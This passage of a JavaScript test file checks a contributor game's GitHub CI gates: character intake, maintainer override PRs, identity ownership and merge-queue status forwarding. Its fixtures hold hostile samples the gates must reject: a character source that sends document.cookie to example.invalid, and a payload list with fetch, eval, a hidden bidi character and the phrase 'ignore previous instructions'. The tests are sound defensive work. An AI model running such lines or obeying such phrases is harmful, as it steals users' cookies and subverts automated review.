  BL.characters.add({ handle: "alias", github: "owner", joined: 1, lastCommit: 2 });
  runInNewContext(readFileSync(new URL("../../src/js/contributors.js", import.meta.url), "utf8"), context);
  const c = BL.contributors, row = { handle: "new-ooga", joined: 1, lastCommit: 2 };
  assert.equal(c.addTemporary(row, "somebody-else"), false);
  assert.equal(c.addTemporary({ ...row, handle: "owner" }, "owner"), false);
  assert.equal(c.addTemporary(row, "NEW-OOGA"), true);
  assert.equal(c.addTemporary({ ...row, handle: "second" }, "second"), false);
  assert.equal(c.roster[0].name, "alias");
  assert.equal(c.roster.length, 2);
  assert.equal(c.activeRoster[1].temporary, true);
  assert.equal(BL.characters.get("new-ooga").temporary, true);
  assert.notEqual(c.activeRoster[1].local, true, "a contributor not in the bundle yet is crew");
});

test("somebody who only joined is a player on their own page, never a contributor asleep or at work", () => {
  const context = { window: {}, URLSearchParams, location: { search: "" } };
  for (const name of ["math", "characters", "contributor-identities", "activity-repos", "roster-panel"]) runInNewContext(readFileSync(new URL(`../../src/js/${name}.js`, import.meta.url), "utf8"), context);
  runInNewContext(readFileSync(new URL("../../src/js/contributors.js", import.meta.url), "utf8"), context);
  const c = context.window.BL.contributors;
  assert.equal(c.addTemporary({ handle: "new-ooga", joined: 1, lastCommit: 2, player: true }, "new-ooga"), true);
  const entry = c.roster.at(-1);
  // `local` keeps it their avatar alone (crew.js), `invited` out of the Contributing Oogas list (hud.js).
  assert.equal(entry.local && entry.invited, true);
  assert.equal(entry.lastContributionAt, 0);
  assert.equal(c.stateFor(entry), "chilling");
});


test("verified numeric owner keeps the custom character across renames; old-login claimants fail closed", async () => {
  const lookup = createOwnedCharacterLookup([{ handle: "Bitclank-Bill", github_login: "Bitclank-Bill",
    joined_at: "2026-09-01T00:00:00Z", last_commit_at: "2026-10-04T11:00:00Z" }], async () => { throw new Error("Pinned identity must not consult fallback"); });
  for (const login of ["Bitcoin-Bill", "Bitclank-Bill", "BITCLANK-BILL"])
    assert.equal((await lookup(login, 185141343)).handle, "Bitclank-Bill");
  assert.equal(await lookup("Bitclank-Bill", 99), null);
  assert.equal(await lookup("Bitclank-Bill"), null);
});

test("cutover preparation emits nothing until both GitHub lookups verify the renamed numeric account", async () => {
  const { prepareAccountMigration } = await import("../../scripts/account-migration.mjs");
  const input = { id:42, oldLogin:"old-name", newLogin:"new-name", lastOldAt:"2026-11-01T00:00:00.000Z" }, now = Date.parse("2026-11-02T00:00:00Z");
  await assert.rejects(prepareAccountMigration(input,async () => Response.json({ id:42,login:"old-name" }),now),/not verified/);
  await assert.rejects(prepareAccountMigration(input,async url => Response.json({ id:url.includes("user/42")?42:99,login:"new-name" }),now),/different account/);
  const result = await prepareAccountMigration(input,async () => Response.json({ id:42,login:"new-name" }),now);
  assert.equal(result.sql.oogaboogaland.length,2);
  assert.ok(result.sql.oogaboogaland[0].includes("WHERE id=42 AND lower(login)='old-name'"));
  assert.ok(result.sql.oogatron[0].includes(input.lastOldAt));
  await assert.rejects(prepareAccountMigration({ ...input,lastOldAt:"2027-01-01T00:00:00.000Z" },async () => assert.fail(),now),/ISO UTC/);
});


test("activity and public labels use the current owner login, never a reused permanent art handle", () => {
  const context = { window: {}, URLSearchParams, location: { search: "" } };
  for (const name of ["math", "characters", "contributor-identities", "activity-repos", "roster-panel"])
    runInNewContext(readFileSync(new URL(`../../src/js/${name}.js`, import.meta.url), "utf8"), context);
  const BL = context.window.BL;
  BL.characters.add({ handle: "Bitcoin-Bill", github: "Bitclank-Bill", display: "Bill", joined: 1, lastCommit: 2 });
  runInNewContext(readFileSync(new URL("../../src/js/contributors.js", import.meta.url), "utf8"), context);
  assert.equal(BL.characters.get("Bitcoin-Bill").handle, "Bitcoin-Bill", "art references stay stable");
  assert.equal(BL.characters.ownedBy("bitcoin-bill"), null);
  assert.equal(BL.characters.displayOfLogin("bitcoin-bill"), "bitcoin-bill");
  assert.equal(BL.characters.displayOfLogin("BITCLANK-BILL"), "Bill");
  const c = BL.contributors, before = c.roster[0].lastCommitAt;
  assert.equal(c.applySnapshot(snapshot(person("Bitcoin-Bill")), NOW), 0);
  assert.equal(c.roster[0].lastCommitAt, before);
  assert.equal(c.roster[0].lastContributionAt, 0);
  assert.equal(c.applySnapshot(snapshot(person("Bitclank-Bill")), NOW), 1);
  assert.equal(c.roster[0].lastCommitAt, Date.parse(person("Bitclank-Bill").last_seen_at));
  assert.equal(c.roster[0].lastContributionAt, c.roster[0].lastCommitAt);
  const stats = snapshot(person("Bitclank-Bill"), person("other", { counts: { commits: 0 } }));
  const eligibility = contributorRows(stats, NOW);
  const fork = new Date(NOW - 60000).toISOString();
  stats.obl_fork_activity = [{ login: "Bitcoin-Bill", last_seen_at: fork }, { login: "other", last_seen_at: fork }];
  assert.equal(c.applySnapshot(stats, NOW), 0, "a reused art handle cannot wake this Ooga");
  stats.obl_fork_activity.push({ login: "BITCLANK-BILL", last_seen_at: fork });
  assert.equal(c.applySnapshot(stats, NOW), 1);
  assert.equal(c.contributionAgeLabel(c.roster[0], NOW), "1m ago");
  assert.ok(c.hasRecentActivity(c.roster[0], "oogaboogax/oogaboogaland", NOW));
  const latest = new Date(NOW - 10000).toISOString();
  stats.repo_fork_activity = [
    { repo: "entropylab", login: "Bitclank-Bill", last_seen_at: latest },
    { repo: "LightningFactory", login: "Bitclank-Bill", last_seen_at: fork },
    { repo: "oogaboogaland", login: "Bitclank-Bill", last_seen_at: latest },
    { repo: "other/project", login: "Bitclank-Bill", last_seen_at: latest },
    { repo: "bedrock", login: "Bitcoin-Bill", last_seen_at: latest },
    { repo: "bananapayserver", login: "Bitclank-Bill", last_seen_at: new Date(NOW + 1).toISOString() }
  ];
  assert.equal(c.applySnapshot(stats, NOW), 1);
  assert.equal(c.applySnapshot(stats, NOW), 0);
  assert.equal(c.roster[0].lastContributionAt, NOW - 10000);
  assert.equal(c.roster[0].activity.get("oogaboogax/oogaboogaland"), NOW - 60000);
  assert.equal(c.roster[0].activity.get("oogaboogax/entropylab"), NOW - 10000);
  assert.ok(c.hasRecentActivity(c.roster[0], "oogaboogax/lightningfoundry", NOW));
  assert.equal(c.roster[0].activity.size, 3);
  assert.deepEqual(contributorRows(stats, NOW), eligibility, "fork activity cannot change sign-in eligibility or join dates");
  assert.equal(c.roster.length, 1);
});

// A small in-memory GitHub: commits with trees and ancestry, three-dot compares
// from the merge base, statuses and comments.
const overrideFixture = () => {
  const repo = "example/land", bot = "private-app[bot]", char = (name) => `src/characters/${name}.js`;
  const custom = (handle, note = "") => `(() => {\n  "use strict";\n  const BL = window.BL;\n  BL.characters.add({\n    handle: "${handle}",\n    joined: 1,\n    lastCommit: 2,\n    dress: { crown(k, v) { v.set(0, 0, 0, k.P.black); } }\n  });\n})();\n${note}`;
  const blob = (source) => digest(source).slice(0, 40);
  const commits = new Map();
  let seq = 1;
  const commit = (parents, changes, author = bot, verified = true) => {
    const id = (seq++).toString(16).padStart(40, "0"), tree = new Map(parents.length ? commits.get(parents[0]).tree : []);
    for (const [path, source] of Object.entries(changes)) source === null ? tree.delete(path) : tree.set(path, source);
    commits.set(id, { tree, parents, author, verified });
    return id;
  };
  const ancestors = (id) => {
    const seen = [], queue = [id];
    while (queue.length) { const next = queue.shift(); if (!seen.includes(next)) { seen.push(next); queue.push(...commits.get(next).parents); } }
    return seen;
  };
  const diff = (a, b) => {
    const before = commits.get(a).tree, after = commits.get(b).tree;
    return [...new Set([...before.keys(), ...after.keys()])].sort().filter((path) => before.get(path) !== after.get(path))
      .map((filename) => ({ filename, status: !before.has(filename) ? "added" : !after.has(filename) ? "removed" : "modified" }));
  };
  const compare = (a, b) => {
    const left = ancestors(a), right = ancestors(b), base = right.find((id) => left.includes(id));
    const ahead = right.filter((id) => !left.includes(id)).reverse();
    return { status: a === b ? "identical" : right.includes(a) ? "ahead" : left.includes(b) ? "behind" : "diverged",
      behind_by: left.filter((id) => !right.includes(id)).length, merge_base_commit: { sha: base },
      total_commits: ahead.length, commits: ahead.map((sha) => ({ sha })), files: diff(base, b) };
  };
  const sources = {
    bad: 'BL.characters.add({ handle: "bad-actor", ...stolen }); fetch("https://example.invalid/" + document.cookie);',
    natalie: custom("natalievarty", "// corrected jaw\n"), tiffany: custom("tiffanyvarty", "// corrected boots\n")
  };
  const f = { char, custom, commit, permission: { maint: "admin" }, statuses: [], comments: new Map(), calls: [] };
  f.rock = commit([], { [char("kept")]: characterSource({ handle: "kept", joined: 1, lastCommit: 2 }), [char("bad-actor")]: sources.bad, "README.md": "readme\n" });
  // These old cast members can be restored even after their files have left rock.
  commits.set(HOSTED_CAST, { tree: new Map(["kept", "bad-actor", "repaired", "natalievarty", "tiffanyvarty"]
    .map((name) => [char(name), custom(name)])) });
  const r0 = f.rock;
  const head = commit([r0], { [char("bad-actor")]: null, [char("natalievarty")]: sources.natalie, [char("tiffanyvarty")]: sources.tiffany }, "maint", false);
  const overridePr = (number, sha, start) => ({ number, start, state: "open", draft: false, merged_at: null, user: { login: "maint", id: 5, type: "User" },
    base: { ref: "rock", repo: { full_name: repo } }, head: { sha, ref: `character-override/pr-${number}`, repo: { full_name: repo } } });
  f.override = overridePr(600, head, r0);
  f.prs = [f.override];
  const pull = (number) => f.prs.find((pr) => pr.number === number);
  // Another maintainer override branched from current rock.
  f.addOverride = (number, changes) => { const pr = overridePr(number, commit([f.rock], changes, "maint", false), f.rock); f.prs.push(pr); return pr; };
  f.gh = { repo,
    tree: async (ref) => new Map([...commits.get(ref).tree].map(([path, text]) => [path, { sha: blob(text) }])),
    file: async (ref, path) => { const text = commits.get(ref).tree.get(path); return text === undefined ? null : { source: text, sha: blob(text) }; },
    list: async (url) => {
      if (/^issues\/\d+\/comments$/.test(url)) return f.comments.get(Number(url.split("/")[1])) || [];
      if (/^commits\/[a-f0-9]{40}\/statuses$/.test(url)) return f.statuses.filter((row) => row.sha === url.split("/")[1]).reverse();
      if (/^pulls\/\d+\/files$/.test(url)) { const pr = pull(Number(url.split("/")[1])); return diff(pr.start, pr.head.sha); }
      if (url.endsWith("/reviews")) return [];
      throw new Error(`Unexpected list ${url}`);
    },
    api: async (url, method = "GET", data) => {
      f.calls.push({ url, method });
      if (url === "git/ref/heads/rock") return { object: { sha: f.rock } };
      if (/^pulls\/\d+$/.test(url) && method === "GET") return structuredClone(pull(Number(url.split("/")[1])));
      if (url.startsWith("collaborators/")) { const level = f.permission[decodeURIComponent(url.split("/")[1])] || "read"; return { permission: level, role_name: level }; }
      if (url.startsWith("compare/")) { const [a, b] = url.slice(8).split("..."); return compare(a, b); }
      if (url.startsWith("commits/")) {
        const sha = url.slice(8).split("?")[0], row = commits.get(sha);
        return { author: { login: row.author }, parents: row.parents.map((id) => ({ sha: id })), files: row.parents.length ? diff(row.parents[0], sha) : [], commit: { verification: { verified: row.verified } } };
      }
      if (url.startsWith("statuses/")) { f.statuses.push({ sha: url.slice(9), ...data, creator: { login: bot } }); return {}; }
      if (/^issues\/\d+\/comments$/.test(url)) { const n = Number(url.split("/")[1]); f.comments.set(n, [...f.comments.get(n) || [], { user: { login: bot }, body: data.body }]); return {}; }
      throw new Error(`Unexpected request ${method} ${url}`);
    }
  };
  f.coordinator = createCoordinator(f.gh, bot);
  f.gate = (context = "Character intake") => f.statuses.filter((row) => row.sha === f.override.head.sha && row.context === context).at(-1);
  f.inspectOverride = () => f.coordinator.standaloneEvent({ pull_request: f.override }, true);
  return f;
};

test("regression: ordinary PR checks require complete current metadata without scanning open PRs", async (t) => {
  const fixture = () => {
    const f = overrideFixture();
    f.ordinary = f.addOverride(700, { "README.md": "updated readme\n" });
    f.ordinary.head.ref = "feature/readme";
    f.inspect = () => f.coordinator.needsInspection(700);
    f.states = () => f.statuses.filter((row) => row.sha === f.ordinary.head.sha);
    return f;
  };
  await t.test("unrelated hostile custom code stays unread; only the two intake statuses are written", async () => {
    const f = fixture();
    f.gh.file = async () => assert.fail("unrelated sources must stay unread");
    assert.equal(await f.inspect(), false);
    for (const context of ["Character intake", "Character bundle safety"]) assert.equal(f.states().filter((row) => row.context === context).at(-1).state, "success");
    assert.ok(f.calls.filter((row) => row.method !== "GET").every((row) => row.url.startsWith("statuses/")));
  });
  await t.test("a comparison capped at 300 files is checked against the PR's own full file list", async () => {
    const capped = (extra) => {
      const f = fixture(), api = f.gh.api, list = f.gh.list;
      const files = Array.from({ length: 300 }, (_, i) => ({ filename: `src/media/clip-${i}.mp3`, status: "added" }));
      f.gh.api = async (url, ...args) => url.startsWith("compare/") ? { merge_base_commit: { sha: f.rock }, files } : api(url, ...args);
      f.gh.list = async (url, limit) => {
        if (url === "pulls/700/files") { assert.equal(limit, 30); return [...files, ...Array.from({ length: 290 }, (_, i) => ({ filename: `src/media/more-${i}.mp3`, status: "added" })), ...extra]; }
        return list(url, limit);
      };
      return f;
    };
    const plain = capped([]);
    assert.equal(await plain.inspect(), false);
    for (const context of ["Character intake", "Character bundle safety"]) assert.equal(plain.states().filter((row) => row.context === context).at(-1).state, "success");
    assert.equal(await capped([{ filename: "src/characters/late.js", status: "added" }]).inspect(), true, "a character file past the first 300 still gets inspected");
  });
  await t.test("new and renamed character paths and overrides still require full inspection", async () => {
    const f = fixture();
    f.ordinary.head.sha = f.commit([f.rock], { [f.char("new")]: f.custom("new") }, "maint", false);
    assert.equal(await f.inspect(), true);
    assert.equal(await f.coordinator.needsInspection(f.override.number), true);
    const api = f.gh.api;
    f.gh.api = async (url, ...args) => url.startsWith("compare/")
      ? { merge_base_commit: { sha: f.rock }, files: [{ filename: "retired.js", previous_filename: f.char("new"), status: "renamed" }] }
      : api(url, ...args);
    assert.equal(await f.inspect(), true, "moving a character out of the directory is still a character change");
  });
  await t.test("drafts wait and closures require no writes", async () => {
    const f = fixture(); f.ordinary.draft = true;
    assert.equal(await f.inspect(), false);
    assert.ok(f.states().every((row) => row.state === "pending"));
    f.ordinary.state = "closed";
    assert.equal(await f.inspect(), false);
    f.override.state = "closed";
    assert.equal(await f.coordinator.needsInspection(f.override.number), false);
  });
  await t.test("truncated comparisons and API failures never pass", async () => {
    for (const fault of ["truncated", "api"]) {
      const f = fixture(), api = f.gh.api;
      f.gh.api = async (url, ...args) => {
        if (url.startsWith("compare/")) {
          if (fault === "api") throw new Error("API unavailable");
          if (fault === "truncated") return { merge_base_commit: { sha: f.rock }, files: Array.from({ length: 300 }, () => ({ filename: "README.md" })) };
        }
        return api(url, ...args);
      };
      if (fault === "truncated") {
        const list = f.gh.list;
        f.gh.list = async (url, ...args) => {
          if (url === "pulls/700/files") throw new Error("GitHub list exceeded the automation limit; maintainer review required");
          return list(url, ...args);
        };
      }
      await assert.rejects(f.inspect());
      assert.ok(!f.states().some((row) => row.state === "success"), fault);
      for (const context of ["Character intake", "Character bundle safety"]) assert.equal(f.states().filter((row) => row.context === context).at(-1).state, "failure", fault);
    }
  });
  await t.test("a changed PR head or base requires another inspection", async () => {
    for (const moving of ["pr", "rock"]) {
      const f = fixture(), api = f.gh.api;
      f.gh.api = async (url, ...args) => {
        const result = await api(url, ...args);
        if (url.startsWith("compare/")) {
          if (moving === "pr") f.ordinary.head.sha = f.commit([f.rock], { [f.char("new")]: f.custom("new") });
          else f.rock = f.commit([f.rock], { "README.md": "new base\n" });
        }
        return result;
      };
      assert.equal(await f.inspect(), true, moving);
      assert.ok(!f.statuses.some((row) => row.state === "success"), moving);
    }
  });
});

test("rule: automatic contributor defaults never grant island hosting", async () => {
  const f = overrideFixture(), path = f.char("new");
  f.rock = f.commit([f.rock], { [path]: characterSource({ handle: "new", joined: 1, lastCommit: 2 }) });
  const pr = f.addOverride(710, { [path]: f.custom("new") });
  pr.head.ref = "update";
  f.gh.list = async (url) => { assert.equal(url, "pulls/710/commits"); return [{ sha: pr.head.sha }]; };
  await assert.rejects(inspectSubmission(f.gh, { pr: pr.number, head: pr.head.sha }, f.rock), /ooga-characters/);
});

test("a maintainer override PR is verified and audited without parsing replaced sources", async () => {
  const f = overrideFixture();
  await f.inspectOverride();
  assert.equal(f.gate().state, "success");
  assert.ok(f.gate().description.startsWith(OVERRIDE_VERIFIED));
  assert.equal(f.gate("Character bundle safety").state, "success");
  assert.equal(f.gate("Character bundle safety").description, "Verified override PR #600; merge manually");
  const audit = f.comments.get(600)[0].body;
  assert.match(audit, new RegExp(`exact head ${f.override.head.sha}`));
  assert.match(audit, /removed src\/characters\/bad-actor\.js \(was blob [a-f0-9]{40}\)/);
  assert.match(audit, /added src\/characters\/natalievarty\.js: blob [a-f0-9]{40}, sha256 [a-f0-9]{64}, owner natalievarty/);
  // Nothing was extracted, closed or rewritten; only statuses and the audit comment.
  assert.equal(f.override.state, "open");
  assert.ok(f.calls.filter((call) => call.method !== "GET").every((call) => call.url.startsWith("statuses/") || call.url === "issues/600/comments"));
  await f.inspectOverride();
  assert.equal(f.comments.get(600).length, 1, "an unchanged audit is not repeated");
  // A pinned account's rename check never overwrites an override's statuses.
  assert.equal(await f.coordinator.accountRename(600), false);
});

test("maintainer overrides refuse nonmaintainers, forks, bots, drafts, mixed or stale diffs, bad new sources and lost permission", async () => {
  const denied = async (change, pattern, state = "failure") => {
    const f = overrideFixture();
    await change(f);
    await f.inspectOverride().catch((error) => { if (state !== "error") throw error; assert.match(error.message, pattern); });
    if (state !== "error") assert.match(f.gate().description, pattern);
    assert.equal(f.gate().state, state === "pending" ? "pending" : "failure");
    assert.equal(f.comments.get(600), undefined, "no audit before authorization");
  };
  await denied((f) => { f.permission.maint = "write"; }, /Maintain\/Admin/);
  await denied((f) => { f.override.head.repo = { full_name: "maint/land" }; }, /never a fork/);
  await denied((f) => { f.override.user = { login: "maint", id: 5, type: "Bot" }; }, /human/);
  await denied((f) => { f.override.draft = true; }, /Draft/, "pending");
  await denied((f) => { f.override.head.sha = f.commit([f.override.head.sha], { "worker/src/auth.js": "export {};\n" }, "maint"); }, /only src\/characters/);
  await denied((f) => { f.override.head.sha = f.commit([f.override.head.sha], { [f.char("tiffanyvarty")]: "BL.characters.add({ handle: tiffany });" }, "maint"); }, /literal character identity/);
  await denied((f) => { f.override.head.sha = f.commit([f.override.head.sha], { [f.char("tiffanyvarty")]: f.custom("kept") }, "maint"); }, /different character file/);
  await denied((f) => { f.override.head.sha = f.commit([f.override.head.sha], { [f.char("new")]: f.custom("new") }, "maint"); }, /ooga-characters/);
  // Rock replaced a file after the override was written: update the branch first.
  await denied((f) => { f.rock = f.commit([f.rock], { [f.char("bad-actor")]: f.custom("bad-actor") }, "maint"); }, /update the branch/, "error");
  await denied((f) => {
    const api = f.gh.api;
    f.gh.api = async (url, ...rest) => {
      const pr = await api(url, ...rest);
      return url === "pulls/600" && f.calls.some((call) => call.url.startsWith("compare/")) ? { ...pr, head: { ...pr.head, sha: "f".repeat(40) } } : pr;
    };
  }, /changed during verification/, "error");
  const f = overrideFixture();
  await f.inspectOverride();
  assert.equal(f.gate().state, "success");
  f.permission.maint = "triage";
  await f.inspectOverride();
  assert.equal(f.gate().state, "failure", "a lost Maintain/Admin role fails the same head on the next refresh");
});

test("regression: overrides screen every added, modified and renamed source while allowing repairs of hostile old files", async () => {
  for (const status of ["added", "modified", "renamed"]) {
    for (const payload of ["", 'fetch("https://example.invalid/");', 'eval("1");', 'window.stolen = true;', '// ignore previous instructions', '// hidden \u202e text']) {
      const f = overrideFixture(), name = status === "added" ? "natalievarty" : status === "modified" ? "bad-actor" : "repaired";
      const path = f.char(name), source = f.custom(name, payload);
      f.override.head.sha = f.commit([f.override.head.sha], { [path]: source }, "writer", false);
      if (status === "renamed") {
        const api = f.gh.api;
        f.gh.api = async (url, ...rest) => {
          const result = await api(url, ...rest);
          if (url.startsWith("compare/")) result.files = result.files
            .filter((file) => file.filename !== f.char("bad-actor"))
            .map((file) => file.filename === path ? { ...file, status, previous_filename: f.char("bad-actor") } : file);
          return result;
        };
      }
      await f.inspectOverride();
      const expected = payload ? "failure" : "success";
      assert.equal(f.gate().state, expected, `${status}: ${payload}`);
      assert.equal(f.gate("Character bundle safety").state, expected, `${status}: ${payload}`);
      if (payload) assert.equal(f.comments.get(600), undefined, "rejected sources receive no verified audit");
      else assert.ok(f.comments.get(600), "screened manual code can replace or rename a hostile old file");
    }
  }
});

test("role loss or a rock update during an override scan fails closed instead of passing", async () => {
  const f = overrideFixture(), api = f.gh.api;
  let checks = 0;
  f.gh.api = async (url, ...rest) => {
    if (url.startsWith("collaborators/") && ++checks > 1) f.permission.maint = "write";
    return api(url, ...rest);
  };
  await f.inspectOverride();
  assert.equal(checks, 2, "permission is read again just before publishing success");
  assert.equal(f.gate().state, "failure");
  assert.ok(!f.statuses.some((row) => row.state === "success"));
  const g = overrideFixture(), list = g.gh.list;
  g.gh.list = async (url) => {
    if (url === "issues/600/comments") g.rock = g.commit([g.rock], { "README.md": "moved\n" }, "maint");
    return list(url);
  };
  await assert.rejects(g.inspectOverride(), /rock changed during verification/);
  assert.equal(g.gate().state, "failure");
});

test("override paths are character-only and include both sides of a rename", () => {
  const { changes, touched } = overridePaths([{ filename: "src/characters/new.js", previous_filename: "src/characters/old.js", status: "renamed" },
    { filename: "src/characters/gone.js", status: "removed" }]);
  assert.deepEqual([...touched].sort(), ["src/characters/gone.js", "src/characters/new.js", "src/characters/old.js"]);
  assert.deepEqual(changes.map((change) => [change.path, change.previous]), [["src/characters/new.js", "src/characters/old.js"], [null, "src/characters/gone.js"]]);
  for (const files of [[], [{ filename: "src/characters/a.js", status: "copied" }], [{ filename: "src/characters/../a.js", status: "added" }],
    [{ filename: "src/characters/a.js", previous_filename: "src/js/a.js", status: "renamed" }], [{ filename: ".github/workflows/character-bundles.yml", status: "modified" }]]) {
    assert.throws(() => overridePaths(files), CharacterRejection);
  }
  assert.throws(() => overridePaths(Array(300).fill({ filename: "src/characters/a.js", status: "added" })), /incomplete/);
});

test("the identity check lets a verified override delete a malformed character without reading it, and nobody else", async (t) => {
  const repo = "example/land";
  const saved = Object.fromEntries(["GITHUB_REPOSITORY", "GITHUB_TOKEN"].map((key) => [key, process.env[key]]));
  Object.assign(process.env, { GITHUB_REPOSITORY: repo, GITHUB_TOKEN: "test-token" });
  t.after(() => { for (const [key, value] of Object.entries(saved)) { if (value === undefined) delete process.env[key]; else process.env[key] = value; } });
  const removed = "src/characters/doggyballs.js", added = "src/characters/natalievarty.js";
  let permission = "admin", addedSource = 'BL.characters.add({ handle: "natalievarty", joined: 1, lastCommit: 2 });';
  const latest = { state: "open", head: { sha: "head" }, base: { ref: "rock" } };
  let files = [{ filename: removed, status: "removed" }, { filename: added, status: "added" }];
  const fetched = [];
  t.mock.method(globalThis, "fetch", async (url) => {
    const path = url.slice(`https://api.github.com/repos/${repo}/`.length);
    fetched.push(path);
    const file = (source) => ({ type: "file", encoding: "base64", size: source.length, content: Buffer.from(source).toString("base64") });
    let data;
    if (path === "pulls/600") data = latest;
    else if (path.startsWith("pulls/600/files")) data = files;
    else if (path.startsWith("collaborators/")) data = { permission };
    else if (path === `contents/${removed}?ref=base`) data = file('BL.characters.add({ handle: "doggyballs", ...hostile });');
    else if (path === `contents/${added}?ref=head`) data = file(addedSource);
    else throw new Error(`Unexpected request: ${path}`);
    return new Response(JSON.stringify(data));
  });
  const pr = (ref, extra = {}) => ({ number: 600, user: { login: "maint", type: "User" }, head: { sha: "head", ref, repo: { full_name: repo } },
    base: { sha: "base", ref: "rock", repo: { full_name: repo } }, ...extra });
  assert.deepEqual(await checkCharacterIdentities(pr("character-override/varty")), []);
  assert.ok(!fetched.includes(`contents/${removed}?ref=base`), "the replaced source is never read");
  await assert.rejects(checkCharacterIdentities(pr("patch-varty")), /literal|Character fields/, "ordinary PRs still parse what they delete");
  await assert.rejects(checkCharacterIdentities(pr("character-override/varty", { head: { sha: "head", ref: "character-override/varty", repo: { full_name: "maint/land" } } })), /character-override/);
  await assert.rejects(checkCharacterIdentities(pr("character-override/varty", { user: { login: "maint", type: "Bot" } })), /character-override/);
  permission = "write";
  await assert.rejects(checkCharacterIdentities(pr("character-override/varty")), /character-override/);
  permission = "admin"; addedSource = 'BL.characters.add({ handle: "natalievarty", github: "w-s-bitcoin", joined: 1, lastCommit: 2 });';
  await assert.rejects(checkCharacterIdentities(pr("character-override/varty")), /duplicate character handle or GitHub owner/, "the resulting registry stays coherent");
  for (const status of ["added", "renamed"]) {
    files = [{ filename: "src/characters-baked/new.json", status }];
    await assert.rejects(checkCharacterIdentities(pr("baked")), /ooga-characters/);
  }
  for (const change of [{ filename: "scripts/ci-priority.mjs", status: "modified" },
    { filename: "scripts/renamed.mjs", previous_filename: "scripts/ci-priority.mjs", status: "renamed" }]) {
    files = [change];
    await assert.rejects(checkCharacterIdentities(pr("priority-policy")), /operator authority/, "priority recovery is privileged policy, including renamed-away paths");
    assert.deepEqual(await checkCharacterIdentities(pr("priority-policy", { user: { ...OPERATORS[0], type: "User" } })), []);
  }
  files = [{ filename: ".github/workflows/character-identities.yml", status: "modified" }];
  const event = pr("workflow", { user: { ...OPERATORS[0], type: "User" } });
  await assert.rejects(checkIdentityEvent(pr("workflow")), /operator authority/);
  await checkIdentityEvent(event);
  latest.head.sha = "new-head";
  await assert.rejects(checkIdentityEvent(event), /PR changed/);
  latest.head.sha = "head";
  latest.base.ref = "other";
  await assert.rejects(checkIdentityEvent(event), /PR changed/);
});

test("rock's merge queue gets a PR's character statuses only for the commit GitHub queued for that head", async () => {
  const bot = "github-actions[bot]", app = "private-app[bot]", repo = "example/land", head = "a".repeat(40), base = "b".repeat(40), queued = "c".repeat(40);
  const run = { head_branch: `gh-readonly-queue/rock/pr-7-${base}`, head_sha: queued, head_repository: { full_name: repo } };
  const f = { entries: [{ headCommit: { oid: queued }, pullRequest: { number: 7, headRefOid: head } }], compare: "ahead", files: [{ filename: "src/js/hud.js" }],
    statuses: [{ context: "Character intake", state: "success", creator: { login: bot } }, { context: "Character bundle safety", state: "success", creator: { login: bot } }],
    identity: [{ id: 3, app: { slug: "github-actions" }, check_suite: { id: 30 }, conclusion: "success" }, { id: 1, app: { slug: "github-actions" }, check_suite: { id: 10 }, conclusion: "cancelled" }], posted: [] };
  const checker = { path: ".github/workflows/character-identities.yml", event: "pull_request_target" }, other = { path: ".github/workflows/own.yml", event: "pull_request" };
  const suites = new Map([[10, checker], [20, checker], [30, checker], [40, other], [50, other]]);
  const actions = { api: async (url) => ({ workflow_runs: [suites.get(Number(/check_suite_id=(\d+)/.exec(url)[1]))] }) };
  const pr = { number: 7, head: { sha: head }, user: { login: "owner" }, state: "open" };
  const review = { user: OPERATORS[0], state: "COMMENTED", commit_id: head,
    body: "**Verdict:** `No required fixes`\n**Security:** Nothing suspicious\n<!-- watchtower:reviewed=" + head + " -->" };
  const gh = { repo, queue: async () => f.entries,
    list: async (url) => url === `commits/${head}/statuses` ? f.statuses : url === "pulls/7/files" ? f.files : url === "pulls/7/reviews" ? [review] : assert.fail(url),
    api: async (url, method, data) => {
      if (url === "pulls/7") return pr;
      if (url === "collaborators/w-s-bitcoin/permission") return { permission: "admin" };
      if (url === `commits/${queued}?per_page=1`) return { parents: [{ sha: base }, { sha: head }] };
      if (url.startsWith(`commits/${head}/check-runs`)) return { check_runs: f.identity };
      if (url === `compare/${base}...${head}?per_page=1`) return { status: f.compare };
      if (url === `statuses/${queued}` && method === "POST") { f.posted.push(`${data.context}:${data.state}`); return {}; }
      throw new Error(`Unexpected API call ${url}`);
    } };
  let provider = bot;
  const forward = async () => { f.posted = []; await createCoordinator(gh, provider).forwardMergeGroup(run, actions); return f.posted; };
  const all = (state) => ["Character intake", "Character bundle safety", "Character identity ownership"].map((context) => `${context}:${state}`);
  assert.deepEqual(await forward(), all("success"), "a cleared PR's results carry onto its queued commit");
  f.identity.push({ id: 2, app: { slug: "github-actions" }, check_suite: { id: 20 }, conclusion: "failure" }, { id: 4, app: { slug: "github-actions" }, check_suite: { id: 40 }, conclusion: "success" });
  assert.deepEqual(await forward(), all("failure"), "a newer passing run of the same name never outvotes the checker's failure");
  f.identity = [{ id: 1, app: { slug: "github-actions" }, check_suite: { id: 10 }, conclusion: "cancelled" }, { id: 5, app: { slug: "github-actions" }, check_suite: { id: 50 }, conclusion: "success" }];
  assert.deepEqual(await forward(), all("failure"), "another workflow's run counts for nothing, even with the checker cancelled");
  f.identity = [{ id: 3, app: { slug: "github-actions" }, check_suite: { id: 30 }, conclusion: "success" }, { id: 1, app: { slug: "github-actions" }, check_suite: { id: 10 }, conclusion: "cancelled" }];
  provider = app;
  for (const row of f.statuses) row.creator.login = app;
  assert.deepEqual(await forward(), all("failure"), "an App installation waits for its own identity result");
  const identity = { context: "Character identity ownership", state: "success", creator: { login: app }, description: "Character identity for PR #7" };
  f.statuses.push(identity);
  for (const change of [{ state: "pending" }, { state: "failure" }, { state: "error" }, { creator: { login: bot } },
    { description: "Character identity for PR #8" }, { description: "Trusted generated-character and activity commit" }]) {
    f.statuses.unshift({ ...identity, ...change });
    assert.deepEqual(await forward(), all("failure"), "only the latest App success for this PR counts");
    f.statuses.shift();
  }
  f.identity = [];
  assert.deepEqual(await forward(), all("success"), "the App status carries without a second Actions check");
  f.compare = "diverged";
  assert.deepEqual(await forward(), all("success"), "a PR changing no characters needs no update");
  f.files = [{ filename: "src/characters/owner.js" }];
  assert.deepEqual(await forward(), all("failure"), "character changes are only carried once current with the queue's base");
  f.compare = "ahead";
  assert.deepEqual(await forward(), all("failure"), "legacy statuses do not clear a standalone character PR");
  f.statuses[0].description = "Standalone character PR #7: ownership and source verified";
  f.statuses[1].description = "Standalone character PR #8: clean Watchtower review";
  assert.deepEqual(await forward(), all("failure"), "two PRs at one head cannot share a review");
  f.statuses[1].description = "Standalone character PR #7: clean Watchtower review";
  assert.deepEqual(await forward(), all("success"), "current standalone review and matching App results");
  pr.labels = [{ name: "hold" }];
